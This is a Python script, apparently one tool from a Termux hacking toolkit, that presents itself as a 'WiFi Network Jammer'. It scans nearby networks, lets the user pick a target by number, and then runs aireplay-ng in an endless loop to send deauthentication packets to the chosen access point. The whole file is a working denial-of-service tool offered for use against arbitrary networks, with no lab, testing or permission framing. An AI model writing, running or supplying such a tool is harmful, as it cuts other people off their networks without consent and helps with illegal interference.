# ╔══════════════════════════════════════╗
# ║  Tool 02 — WiFi Network Jammer       ║
# ╚══════════════════════════════════════╝

import os
import subprocess
import time

GREEN  = "\033[92m"
CYAN   = "\033[96m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

def jam_wifi():
    print(CYAN + BOLD + """
╔══════════════════════════════════════╗
║      WiFi Network Jammer             ║
╚══════════════════════════════════════╝
""" + RESET)

    # Scan available networks
    print(YELLOW + "  [*] Scanning nearby networks...\n" + RESET)

    scan = subprocess.run(
        ["termux-wifi-scaninfo"],
        capture_output=True, text=True, timeout=10
    )

    if not scan.stdout.strip():
        print(RED + "  [!] No networks found or termux-api not installed." + RESET)
        print(CYAN + "  Install: pkg install termux-api" + RESET)
        input(GREEN + "\n  Press Enter to return..." + RESET)
        return

    import json
    try:
        networks = json.loads(scan.stdout)
    except Exception:
        print(RED + "  [!] Failed to parse scan results." + RESET)
        input(GREEN + "\n  Press Enter to return..." + RESET)
        return

    print(GREEN + f"  Found {len(networks)} network(s):\n" + RESET)
    for i, net in enumerate(networks, 1):
        ssid  = net.get("ssid", "Hidden")
        bssid = net.get("bssid", "??:??:??:??:??:??")
        level = net.get("level", "?")
        print(YELLOW + f"  [{i:02d}] SSID  : {ssid}" + RESET)
        print(GREEN  + f"       BSSID : {bssid}  │  Signal: {level} dBm\n" + RESET)

    target = input(CYAN + "  Enter number to target → " + RESET).strip()

    try:
        idx    = int(target) - 1
        chosen = networks[idx]
        bssid  = chosen.get("bssid", "")
        ssid   = chosen.get("ssid", "")
    except (ValueError, IndexError):
        print(RED + "  [!] Invalid selection." + RESET)
        input(GREEN + "\n  Press Enter to return..." + RESET)
        return

    print(YELLOW + f"\n  [*] Targeting: {ssid} ({bssid})" + RESET)
    print(RED + BOLD + "  [*] Sending deauth packets... CTRL+C to stop\n" + RESET)

    # aireplay-ng deauth (needs aircrack-ng + monitor mode)
    # On Termux this requires root + patched kernel
    cmd = f"su -c 'aireplay-ng --deauth 0 -a {bssid} wlan0mon'"
    try:
        while True:
            os.system(cmd)
            time.sleep(0.1)
    except KeyboardInterrupt:
        print(GREEN + "\n\n  [*] Jammer stopped." + RESET)

    input(GREEN + "\n  Press Enter to return..." + RESET)
